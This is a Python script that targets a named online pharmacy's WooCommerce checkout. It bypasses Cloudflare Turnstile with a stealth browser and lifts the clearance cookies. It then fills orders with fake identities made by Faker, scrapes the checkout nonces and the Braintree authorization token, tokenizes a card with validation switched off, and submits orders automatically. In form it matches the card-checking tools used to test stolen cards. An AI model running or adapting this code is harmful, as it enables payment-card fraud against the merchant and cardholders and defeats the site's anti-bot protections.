# Standard Libraries
import asyncio
import base64
import json
import random
import re
import time
import uuid

from datetime import datetime
from dataclasses import dataclass, field
from typing import Optional
from urllib.parse import urlparse

# External Libraries
import requests
import user_agent

from curl_cffi import requests as curl_requests, CurlMime
from faker import Faker
from camoufox.async_api import AsyncCamoufox

# Session — single instance for the whole run
r = curl_requests.Session()

# Faker
fake = Faker("en_US")

f = fake.first_name()
l = fake.last_name()
t = fake.state_abbr()
k = f"{f} {l}"
e = f"{f.lower()}.{l.lower()}@gmail.com"
s = fake.street_address()
c = fake.city()
p = fake.postcode()
ph = fake.phone_number()
u = user_agent.generate_user_agent()
sess = str(uuid.uuid4())


ENABLE_RECAPTCHA_V3 = False
ENABLE_CF_TURNSTILE = True

TARGET_URL = "https://pureprescriptions.com/"
PROXY = None
HEADLESS = True
TIMEOUT = 60000
POLL_INTERVAL = 1.0

RECAPTCHA_RELOAD_PATTERNS = (
    "recaptcha/api2/reload",
    "recaptcha/enterprise/reload",
)


cookies: dict = {}
cf_turnstile_token: Optional[str] = None
recaptcha_v3_token: Optional[str] = None
result: Optional["GateResult"] = None


@dataclass
class GateResult:
    cleared: bool
    cookie: Optional[str] = None
    token: Optional[str] = None
    recaptcha_v3_token: Optional[str] = None
    cookies: list = field(default_factory=list)
    challenge_type: str = "unknown"
    error: Optional[str] = None
    page_url: Optional[str] = None
    page_title: Optional[str] = None


class CloudflareGate:
    TURNSTILE_IFRAME = "iframe[src*='challenges.cloudflare.com']"
    CHALLENGE_MARKERS = (
        "Just a moment",
        "Checking your browser",
        "cf-browser-verification",
        "challenge-platform",
    )
    TURNSTILE_INPUT = "input[name='cf-turnstile-response']"
    TURNSTILE_TEXTAREA = "textarea[name='cf-turnstile-response']"

    def __init__(
        self,
        target_url: str,
        proxy: Optional[str] = None,
        headless: bool = True,
        timeout: int = TIMEOUT,
        poll_interval: float = POLL_INTERVAL,
    ):
        parsed = urlparse(target_url)
        if parsed.scheme not in ("http", "https") or not parsed.netloc:
            raise ValueError(f"invalid target url: {target_url}")

        self.url = target_url
        self.proxy = proxy
        self.headless = headless
        self.timeout = timeout
        self.poll_interval = poll_interval

    def _launch(self):
        options = {"headless": self.headless}
        if self.proxy:
            parsed_proxy = urlparse(self.proxy)
            proxy_config = {
                "server": f"{parsed_proxy.scheme}://{parsed_proxy.hostname}:{parsed_proxy.port}"
            }
            if parsed_proxy.username and parsed_proxy.password:
                proxy_config["username"] = parsed_proxy.username
                proxy_config["password"] = parsed_proxy.password
            options["proxy"] = proxy_config
        return AsyncCamoufox(**options)

    async def _detect_challenge(self, page) -> tuple[str, Optional[str]]:
        try:
            html = await page.content()
        except Exception as exc:
            return "error", str(exc)

        if "cf-turnstile-response" in html or "cf-turnstile" in html:
            return "turnstile", None

        for marker in self.CHALLENGE_MARKERS:
            if marker.lower() in html.lower():
                return "challenge", None

        return "clear", None

    async def _wait_turnstile_token(self, page) -> tuple[Optional[str], list, Optional[str]]:
        loop = asyncio.get_running_loop()
        deadline = loop.time() + self.timeout / 1000
        last_cookies = []
        cookie_error = None

        while loop.time() < deadline:
            if page.is_closed():
                return None, last_cookies, "Page closed during wait"
            try:
                last_cookies = await page.context.cookies()
            except Exception as exc:
                cookie_error = f"Failed to read cookies: {exc}"

            try:
                token = await page.evaluate(
                    f"""
                    (() => {{
                        const el = document.querySelector("{self.TURNSTILE_INPUT}")
                                 || document.querySelector("{self.TURNSTILE_TEXTAREA}");
                        return el ? el.value : null;
                    }})()
                    """
                )
                if token and len(token) > 20:
                    return token, last_cookies, cookie_error
            except Exception:
                pass

            try:
                iframe_element = page.frame_locator(self.TURNSTILE_IFRAME)
                checkbox = iframe_element.locator("input[type='checkbox']")
                if await checkbox.count() > 0:
                    await checkbox.first.click(force=True, timeout=2000)
                else:
                    iframe = page.locator(self.TURNSTILE_IFRAME).first
                    if await iframe.is_visible():
                        await iframe.click(force=True, timeout=2000)
            except Exception:
                pass

            await asyncio.sleep(self.poll_interval)

        return None, last_cookies, "turnstile token timeout"

    async def _wait_clearance(self, page) -> tuple[Optional[str], list, Optional[str]]:
        loop = asyncio.get_running_loop()
        deadline = loop.time() + self.timeout / 1000
        last_cookies = []
        cookie_error = None

        while loop.time() < deadline:
            if page.is_closed():
                return None, last_cookies, "Page closed during wait"
            try:
                last_cookies = await page.context.cookies()
            except Exception as exc:
                cookie_error = f"Failed to read cookies: {exc}"

            for ck in last_cookies:
                if ck.get("name") == "cf_clearance" and ck.get("value"):
                    return ck["value"], last_cookies, cookie_error

            await asyncio.sleep(self.poll_interval)

        return None, last_cookies, "cf_clearance timeout"

    async def solve(self) -> GateResult:
        kind = "unknown"
        cleared = False
        token = None
        cookie = None
        final_cookies = []
        error_msg = None
        page_url = None
        page_title = None
        recaptcha_holder = {"token": None}
        on_response = None

        try:
            async with self._launch() as browser:
                page = await browser.new_page()

                if ENABLE_RECAPTCHA_V3:
                    async def on_response(response):
                        try:
                            if any(p in response.url for p in RECAPTCHA_RELOAD_PATTERNS):
                                raw = await response.body()
                                text = raw.decode("utf-8", errors="ignore")
                                m = re.search(r'rresp","(.+?)"', text)
                                if m:
                                    recaptcha_holder["token"] = m.group(1)
                        except Exception:
                            pass
                    page.on("response", on_response)

                try:
                    await page.goto(self.url, timeout=self.timeout)
                    await asyncio.sleep(2)

                    if ENABLE_CF_TURNSTILE:
                        kind, detect_err = await self._detect_challenge(page)

                        if kind == "error":
                            error_msg = f"Detection failed: {detect_err}"
                        elif kind == "turnstile":
                            token, final_cookies, wait_err = await self._wait_turnstile_token(page)
                            if token:
                                cleared = True
                                if wait_err:
                                    error_msg = wait_err
                            else:
                                error_msg = wait_err
                        elif kind == "challenge":
                            cookie, final_cookies, wait_err = await self._wait_clearance(page)
                            if cookie:
                                cleared = True
                                if wait_err:
                                    error_msg = wait_err
                            else:
                                error_msg = wait_err
                        else:
                            try:
                                final_cookies = await page.context.cookies()
                                cleared = True
                            except Exception as exc:
                                error_msg = f"Failed to read cookies: {exc}"
                    else:
                        try:
                            final_cookies = await page.context.cookies()
                            cleared = True
                        except Exception as exc:
                            error_msg = f"Failed to read cookies: {exc}"

                    if ENABLE_RECAPTCHA_V3 and not recaptcha_holder["token"]:
                        loop = asyncio.get_running_loop()
                        short_deadline = loop.time() + min(5.0, self.timeout / 1000)
                        while loop.time() < short_deadline:
                            if recaptcha_holder["token"]:
                                break
                            await asyncio.sleep(self.poll_interval)

                except Exception as exc:
                    error_msg = str(exc) if not error_msg else f"{error_msg}; {exc}"
                finally:
                    if on_response is not None:
                        try:
                            page.remove_listener("response", on_response)
                        except Exception:
                            pass

                    if not page.is_closed():
                        try:
                            latest = await page.context.cookies()
                            if latest:
                                final_cookies = latest
                        except Exception as exc:
                            if not error_msg:
                                error_msg = f"Failed final cookie read: {exc}"

                        page_url = page.url
                        try:
                            page_title = await page.title()
                        except Exception:
                            pass
                    elif not error_msg:
                        error_msg = "Page or browser closed unexpectedly before completion"

        except Exception as exc:
            if not error_msg:
                error_msg = str(exc)

        recaptcha_token = recaptcha_holder["token"] if ENABLE_RECAPTCHA_V3 else None
        turnstile_token = token if ENABLE_CF_TURNSTILE else None

        return GateResult(
            cleared=cleared,
            cookie=cookie,
            token=turnstile_token,
            recaptcha_v3_token=recaptcha_token,
            cookies=final_cookies,
            challenge_type=kind,
            error=error_msg,
            page_url=page_url,
            page_title=page_title,
        )


async def run_once(
    url: str = TARGET_URL,
    proxy: Optional[str] = PROXY,
    headless: bool = HEADLESS,
) -> GateResult:
    global cookies, cf_turnstile_token, recaptcha_v3_token

    gate = CloudflareGate(target_url=url, proxy=proxy, headless=headless)
    res = await gate.solve()

    cookies = {ck["name"]: ck["value"] for ck in res.cookies if ck.get("name")}
    cf_turnstile_token = res.token
    recaptcha_v3_token = res.recaptcha_v3_token

    return res


# ============================================================
#  TRACKER — HTTP & Cookies (read-only)
# ============================================================

_prev_cookies_snapshot: dict = {}
_request_counter = 0


def _snapshot_cookies(session):
    if session is None:
        return {}
    out = {}
    try:
        cj = session.cookies
        if hasattr(cj, "get_dict"):
            d = cj.get_dict()
            if isinstance(d, dict):
                for kk, vv in d.items():
                    if isinstance(vv, str):
                        out[kk] = vv
                    elif isinstance(vv, dict):
                        for sub in vv.values():
                            if isinstance(sub, dict) and "value" in sub:
                                name = sub.get("name") or kk
                                out[name] = sub["value"]
                            elif isinstance(sub, list):
                                for item in sub:
                                    if isinstance(item, dict) and item.get("name"):
                                        out[item["name"]] = item.get("value")
                if out:
                    return out
        jar = getattr(cj, "jar", None) or cj
        for ck in jar:
            if isinstance(ck, dict):
                name, value = ck.get("name"), ck.get("value")
            else:
                name = getattr(ck, "name", None)
                value = getattr(ck, "value", None)
            if name:
                out[name] = value
    except Exception:
        pass
    return out


def _diff_cookies(before: dict, after: dict):
    added = sorted(n for n in after if n not in before)
    removed = sorted(n for n in before if n not in after)
    updated = sorted(n for n in after if n in before and after[n] != before[n])
    unchanged = sorted(n for n in after if n in before and after[n] == before[n])
    return added, updated, removed, unchanged


def _track_request(session, method, url, response, start_time, error=None):
    global _request_counter, _prev_cookies_snapshot
    _request_counter += 1
    elapsed = time.time() - start_time

    is_external = session is None

    if is_external:
        before, after = {}, {}
    else:
        before = _prev_cookies_snapshot
        after = _snapshot_cookies(session)

    added, updated, removed, unchanged = _diff_cookies(before, after)

    status = getattr(response, "status_code", None) if response is not None else None
    reason = getattr(response, "reason", "") if response is not None else ""
    status_str = f"{status} {reason}".strip() if status else "N/A"

    final_url = None
    if response is not None:
        try:
            final_url = str(response.url)
        except Exception:
            final_url = None

    http_ok = response is not None and status is not None and 200 <= status < 400

    print(f"\n========== REQUEST #{_request_counter} ==========")
    print(f"Method: {method}")
    print(f"URL: {url}")
    if is_external:
        print("Session: EXTERNAL (not r)")
    print(f"Status: {status_str}")
    print(f"Time: {elapsed:.2f}s")
    if final_url and final_url != url:
        print(f"Final URL: {final_url}")
    print(f"HTTP Result: {'SUCCESS' if http_ok else 'FAILED'}")
    if error:
        print(f"Error: {error}")

    print("========== COOKIES ==========")
    if is_external:
        print("Cookie tracking: N/A (external request)")
    else:
        print(f"Total Before: {len(before)}")
        print(f"Total After: {len(after)}")

        all_names = sorted(set(list(before.keys()) + list(after.keys())))
        for name in all_names:
            if name in added:
                mark = "ADDED"
            elif name in updated:
                mark = "UPDATED"
            elif name in removed:
                mark = "REMOVED"
            else:
                mark = "UNCHANGED"
            print(f"  {name}: {mark}")

        print(f"New Cookies: {len(added)}")
        print(f"Updated Cookies: {len(updated)}")
        print(f"Removed Cookies: {len(removed)}")
        print(f"cf_clearance present: {'YES' if 'cf_clearance' in after else 'NO'}")

    print("========== REQUEST RESULT ==========")
    print(f"HTTP: {'SUCCESS' if http_ok else 'FAILED'}")
    print("Operation: NOT VERIFIED")
    print("=" * 40)

    if not is_external:
        _prev_cookies_snapshot = after


def _tracked(session, method, url, **kwargs):
    start = time.time()
    try:
        if session is None:
            response = getattr(requests, method.lower())(url, **kwargs)
        else:
            response = getattr(session, method.lower())(url, **kwargs)
    except Exception as exc:
        _track_request(session, method, url, None, start, error=str(exc))
        raise
    _track_request(session, method, url, response, start, error=None)
    return response


# ============================================================
#  BROWSER PHASE — run once, extract cookies
# ============================================================

if __name__ == "__main__":
    start_time = time.time()
    result = asyncio.run(run_once())
    elapsed_time = time.time() - start_time

    print("=" * 40)
    print("BROWSER PHASE SUMMARY")
    print("=" * 40)
    print("Cleared:", result.cleared)
    print("Challenge type:", result.challenge_type)
    print("Cookie count:", len(cookies))
    print(
        "cf_clearance present:",
        any(
            ck.get("name") == "cf_clearance" and bool(ck.get("value"))
            for ck in result.cookies
        ),
    )
    print("Turnstile token present:", bool(cf_turnstile_token))
    print("reCAPTCHA v3 token present:", bool(recaptcha_v3_token))
    if result.error:
        print("Extraction error:", result.error)
    print(f"Browser phase time: {elapsed_time:.2f}s")
    print()


# ============================================================
#  SESSION SEEDING — load extracted cookies into r once
# ============================================================

if cookies:
    _loaded = 0
    for _name, _value in cookies.items():
        if not _name or _value is None:
            continue
        try:
            r.cookies.set(_name, str(_value), domain="pureprescriptions.com", path="/")
            _loaded += 1
        except Exception:
            pass
    _prev_cookies_snapshot = _snapshot_cookies(r)
    print(f"[SESSION] Seeded {_loaded}/{len(cookies)} cookie(s) into HTTP session.")
    print("[SESSION] Subsequent requests use them automatically; Set-Cookie updates handled by the session.")
else:
    _prev_cookies_snapshot = _snapshot_cookies(r)
    print("[SESSION] WARNING: cookies is empty — browser extraction returned nothing.")
    if result is not None and result.error:
        print("[SESSION] Reason:", result.error)


# ============================================================
#  HTTP PHASE — first request uses seeded session cookies
# ============================================================

headers = {
    'authority': 'pureprescriptions.com',
    'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
    'accept-language': 'ar-IQ,ar;q=0.9,en-US;q=0.8,en;q=0.7',
    'referer': 'https://pureprescriptions.com/',
    'sec-ch-ua': '"Chromium";v="139", "Not;A=Brand";v="99"',
    'sec-ch-ua-arch': '""',
    'sec-ch-ua-bitness': '""',
    'sec-ch-ua-full-version': '"139.0.7339.0"',
    'sec-ch-ua-full-version-list': '"Chromium";v="139.0.7339.0", "Not;A=Brand";v="99.0.0.0"',
    'sec-ch-ua-mobile': '?1',
    'sec-ch-ua-model': '"MTN-NX1"',
    'sec-ch-ua-platform': '"Android"',
    'sec-ch-ua-platform-version': '"16.0.0"',
    'sec-fetch-dest': 'document',
    'sec-fetch-mode': 'navigate',
    'sec-fetch-site': 'same-origin',
    'sec-fetch-user': '?1',
    'upgrade-insecure-requests': '1',
    'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36',
}

response = _tracked(
    r, "GET",
    'https://pureprescriptions.com/product-category/womens-health/',
    headers=headers,
)


headers = {
    'authority': 'pureprescriptions.com',
    'accept': 'application/json, text/javascript, */*; q=0.01',
    'accept-language': 'ar-IQ,ar;q=0.9,en-US;q=0.8,en;q=0.7',
    'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
    'origin': 'https://pureprescriptions.com',
    'referer': 'https://pureprescriptions.com/product-category/womens-health/',
    'sec-ch-ua': '"Chromium";v="139", "Not;A=Brand";v="99"',
    'sec-ch-ua-arch': '""',
    'sec-ch-ua-bitness': '""',
    'sec-ch-ua-full-version': '"139.0.7339.0"',
    'sec-ch-ua-full-version-list': '"Chromium";v="139.0.7339.0", "Not;A=Brand";v="99.0.0.0"',
    'sec-ch-ua-mobile': '?1',
    'sec-ch-ua-model': '"MTN-NX1"',
    'sec-ch-ua-platform': '"Android"',
    'sec-ch-ua-platform-version': '"16.0.0"',
    'sec-fetch-dest': 'empty',
    'sec-fetch-mode': 'cors',
    'sec-fetch-site': 'same-origin',
    'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36',
    'x-requested-with': 'XMLHttpRequest',
}

params = {
    'wc-ajax': 'add_to_cart',
}

data = {
    'product_id': '719306',
    'quantity': '1',
}

response = _tracked(
    r, "POST",
    'https://pureprescriptions.com/',
    params=params, headers=headers, data=data,
)


headers = {
    'authority': 'pureprescriptions.com',
    'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
    'accept-language': 'ar-IQ,ar;q=0.9,en-US;q=0.8,en;q=0.7',
    'purpose': 'prefetch',
    'referer': 'https://pureprescriptions.com/checkout/',
    'sec-fetch-dest': 'empty',
    'sec-fetch-mode': 'no-cors',
    'sec-fetch-site': 'none',
    'sec-purpose': 'prefetch',
    'upgrade-insecure-requests': '1',
    'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36',
}

response = _tracked(
    r, "GET",
    'https://pureprescriptions.com/checkout/',
    headers=headers,
)

au = None

m = re.search(
    r'_braintree_client_token\s*[=:]\s*\[\s*"([^"]+)"',
    response.text,
    re.S,
)

if m:
    s_tok = m.group(1).strip()
    s_tok += "=" * (-len(s_tok) % 4)
    token_data = json.loads(base64.urlsafe_b64decode(s_tok).decode("utf-8"))
    au = token_data.get("authorizationFingerprint")
    print("authorizationFingerprint:", au)
else:
    print("braintree client token not found")

m = re.search(r'name="woocommerce-process-checkout-nonce"[^>]*value="([^"]+)"', response.text)
non = m.group(1) if m else None
print('woocommerce-process-checkout-nonce:', non)

m = re.search(r'name="_wwp_nonce"[^>]*value="([^"]+)"', response.text)
wwp = m.group(1) if m else None
print('_wwp_nonce:', wwp)


headers = {
    'authority': 'payments.braintree-api.com',
    'accept': '*/*',
    'accept-language': 'ar-IQ,ar;q=0.9,en-US;q=0.8,en;q=0.7',
    'authorization': f'Bearer {au}',
    'braintree-version': '2018-05-10',
    'content-type': 'application/json',
    'origin': 'https://assets.braintreegateway.com',
    'referer': 'https://assets.braintreegateway.com/',
    'sec-ch-ua': '"Chromium";v="139", "Not;A=Brand";v="99"',
    'sec-ch-ua-mobile': '?1',
    'sec-ch-ua-platform': '"Android"',
    'sec-fetch-dest': 'empty',
    'sec-fetch-mode': 'cors',
    'sec-fetch-site': 'cross-site',
    'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36',
}

json_data = {
    'clientSdkMetadata': {
        'source': 'client',
        'integration': 'custom',
        'sessionId': sess,
    },
    'query': 'mutation TokenizeCreditCard($input: TokenizeCreditCardInput!) {   tokenizeCreditCard(input: $input) {     token     creditCard {       bin       brandCode       last4       cardholderName       expirationMonth      expirationYear      binData {         prepaid         healthcare         debit         durbinRegulated         commercial         payroll         issuingBank         countryOfIssuance         productId         business         consumer         purchase         corporate       }     }   } }',
    'variables': {
        'input': {
            'creditCard': {
                'number': '4242424242424242',
                'expirationMonth': '12',
                'expirationYear': '2034',
                'cvv': '123',
                'billingAddress': {
                    'postalCode': p,
                    'streetAddress': s,
                },
            },
            'options': {
                'validate': False,
            },
        },
    },
    'operationName': 'TokenizeCreditCard',
}

response = _tracked(
    None, "POST",
    'https://payments.braintree-api.com/graphql',
    headers=headers, json=json_data,
)

tok = response.json()['data']['tokenizeCreditCard']['token']
print("tokenizeCreditCard:", tok)

client = str(uuid.uuid4())


headers = {
    'authority': 'pureprescriptions.com',
    'accept': 'application/json, text/javascript, */*; q=0.01',
    'accept-language': 'ar-IQ,ar;q=0.9,en-US;q=0.8,en;q=0.7',
    'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
    'origin': 'https://pureprescriptions.com',
    'referer': 'https://pureprescriptions.com/checkout/',
    'sec-ch-ua': '"Chromium";v="139", "Not;A=Brand";v="99"',
    'sec-ch-ua-arch': '""',
    'sec-ch-ua-bitness': '""',
    'sec-ch-ua-full-version': '"139.0.7339.0"',
    'sec-ch-ua-full-version-list': '"Chromium";v="139.0.7339.0", "Not;A=Brand";v="99.0.0.0"',
    'sec-ch-ua-mobile': '?1',
    'sec-ch-ua-model': '"MTN-NX1"',
    'sec-ch-ua-platform': '"Android"',
    'sec-ch-ua-platform-version': '"16.0.0"',
    'sec-fetch-dest': 'empty',
    'sec-fetch-mode': 'cors',
    'sec-fetch-site': 'same-origin',
    'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36',
    'x-requested-with': 'XMLHttpRequest',
}

params = {
    'wc-ajax': 'checkout',
}

data = [
    ('wc_order_attribution_source_type', 'typein'),
    ('wc_order_attribution_referrer', '(none)'),
    ('wc_order_attribution_utm_campaign', '(none)'),
    ('wc_order_attribution_utm_source', '(direct)'),
    ('wc_order_attribution_utm_medium', '(none)'),
    ('wc_order_attribution_utm_content', '(none)'),
    ('wc_order_attribution_utm_id', '(none)'),
    ('wc_order_attribution_utm_term', '(none)'),
    ('wc_order_attribution_utm_source_platform', '(none)'),
    ('wc_order_attribution_utm_creative_format', '(none)'),
    ('wc_order_attribution_utm_marketing_tactic', '(none)'),
    ('wc_order_attribution_session_entry', 'https://pureprescriptions.com/'),
    ('wc_order_attribution_session_start_time', datetime.now().strftime("%Y-%m-%d %H:%M:%S")),
    ('wc_order_attribution_session_pages', '4'),
    ('wc_order_attribution_session_count', '1'),
    ('wc_order_attribution_user_agent', 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36'),
    ('checkout_qty_941247095a326f806ffd24f912e6e382', '1'),
    ('autoship_frequency|941247095a326f806ffd24f912e6e382', '15'),
    ('account_password', 'Williams#123CR7o'),
    ('billing_email', e),
    ('billing_first_name', f),
    ('billing_last_name', l),
    ('ship_to_different_address', '1'),
    ('shipping_first_name', f),
    ('shipping_last_name', l),
    ('shipping_company', k),
    ('shipping_country', 'US'),
    ('shipping_address_1', s),
    ('shipping_address_2', ''),
    ('shipping_city', c),
    ('shipping_state', t),
    ('shipping_postcode', p),
    ('shipping_phone', ph),
    ('order_comments', ''),
    ('_wwp_nonce', wwp),
    ('_wp_http_referer', '/checkout/'),
    ('billing_company', k),
    ('billing_country', 'US'),
    ('billing_address_1', s),
    ('billing_address_2', ''),
    ('billing_city', c),
    ('billing_state', t),
    ('billing_postcode', p),
    ('billing_phone', ph),
    ('payment_method', 'braintree_cc'),
    ('braintree_cc_nonce_key', tok),
    ('braintree_cc_device_data', f'{{"correlation_id":"{client}"}}'),
    ('braintree_cc_3ds_nonce_key', ''),
    ('braintree_paypal_nonce_key', ''),
    ('braintree_paypal_device_data', f'{{"correlation_id":"{client}"}}'),
    ('braintree_applepay_nonce_key', ''),
    ('braintree_applepay_device_data', f'{{"correlation_id":"{client}"}}'),
    ('woocommerce-process-checkout-nonce', non),
    ('_wp_http_referer', '/?wc-ajax=update_order_review'),
    ('shipping_method[0]', 'flat_rate:10'),
    ('wc-points-rewards-max-points', '0'),
    ('pp2026_billing_same_as_shipping', '1'),
]

response = _tracked(
    r, "POST",
    'https://pureprescriptions.com/',
    params=params, headers=headers, data=data,
)


headers = {
    'authority': 'pureprescriptions.com',
    'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
    'accept-language': 'ar-IQ,ar;q=0.9,en-US;q=0.8,en;q=0.7',
    'referer': 'https://pureprescriptions.com/my-account/payment-methods/',
    'sec-ch-ua': '"Chromium";v="139", "Not;A=Brand";v="99"',
    'sec-ch-ua-arch': '""',
    'sec-ch-ua-bitness': '""',
    'sec-ch-ua-full-version': '"139.0.7339.0"',
    'sec-ch-ua-full-version-list': '"Chromium";v="139.0.7339.0", "Not;A=Brand";v="99.0.0.0"',
    'sec-ch-ua-mobile': '?1',
    'sec-ch-ua-model': '"MTN-NX1"',
    'sec-ch-ua-platform': '"Android"',
    'sec-ch-ua-platform-version': '"16.0.0"',
    'sec-fetch-dest': 'document',
    'sec-fetch-mode': 'navigate',
    'sec-fetch-site': 'same-origin',
    'sec-fetch-user': '?1',
    'upgrade-insecure-requests': '1',
    'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36',
}

response = _tracked(
    r, "GET",
    'https://pureprescriptions.com/my-account/add-payment-method/',
    headers=headers,
    )
